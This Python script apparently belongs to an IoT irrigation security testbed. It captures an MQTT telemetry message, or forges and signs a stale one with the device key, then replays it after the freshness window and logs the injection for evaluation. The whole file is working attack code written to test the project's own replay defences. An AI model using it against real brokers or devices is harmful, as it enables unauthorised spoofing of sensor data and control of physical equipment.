"""Attack script: Replay Attack.

Captures a legitimate message and resends it after the freshness window has elapsed.
"""

import argparse
import json
import logging
import os
import sys
import time

BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if BASE not in sys.path:
    sys.path.insert(0, BASE)

try:
    import paho.mqtt.client as mqtt
except ImportError:
    mqtt = None

from central.cfg import cfg
from central import storage

logging.basicConfig(level=logging.INFO, format="[%(asctime)s] [REPLAY_ATTACK] %(message)s")
logger = logging.getLogger("attack.replay")


def main():
    parser = argparse.ArgumentParser(description="Attack: Replay captured telemetry message")
    parser.add_argument("--dev", default="dev-001", help="Target device")
    parser.add_argument("--wait", type=float, default=35.0, help="Delay seconds before replay (> freshness_window)")
    parser.add_argument("--host", default="localhost", help="Broker host")
    parser.add_argument("--port", type=int, default=1883, help="Broker port")
    args = parser.parse_args()

    if mqtt is None:
        logger.error("paho-mqtt required")
        return

    captured_message = None

    def on_message(client, userdata, msg):
        nonlocal captured_message
        if captured_message is None:
            captured_message = msg.payload
            logger.info("Captured legitimate telemetry from %s: %s", msg.topic, captured_message.decode("utf-8"))

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="replay_sniffer")
    client.on_message = on_message

    try:
        client.connect(args.host, args.port, keepalive=30)
        client.loop_start()
        topic = f"irrigation/{args.dev}/telemetry"
        client.subscribe(topic, qos=1)
        logger.info("Listening for a legitimate message on %s...", topic)

        start = time.time()
        while captured_message is None and (time.time() - start) < 30.0:
            time.sleep(0.5)

        if not captured_message:
            logger.warning("No message captured; generating synthetic past message for replay test")
            key = cfg.load_device_key(args.dev) or b"0" * 32
            now = time.time()
            from central import security
            syn_msg = {
                "v": 1, "dev": args.dev, "boot": 1, "seq": 1, "ts": int(now - args.wait), "buf": 0,
                "soil": 2300, "temp": 240, "hum": 500, "lux": 1000, "lvl": 100, "pir": 0, "pump": 0, "flags": 0
            }
            syn_msg["mac"] = security.sign(key, syn_msg)
            captured_message = json.dumps(syn_msg).encode("utf-8")
        else:
            logger.info("Waiting %fs to ensure freshness window expiration...", args.wait)
            time.sleep(args.wait)

        inject_ts = time.time()
        client.publish(topic, captured_message, qos=1)
        storage.insert_injection(inject_ts, "REPLAY", {"dev": args.dev, "payload": captured_message.decode("utf-8")})
        logger.info("Replayed captured message on %s at %f", topic, inject_ts)

    finally:
        time.sleep(1)
        client.loop_stop()
        client.disconnect()


if __name__ == "__main__":
    main()
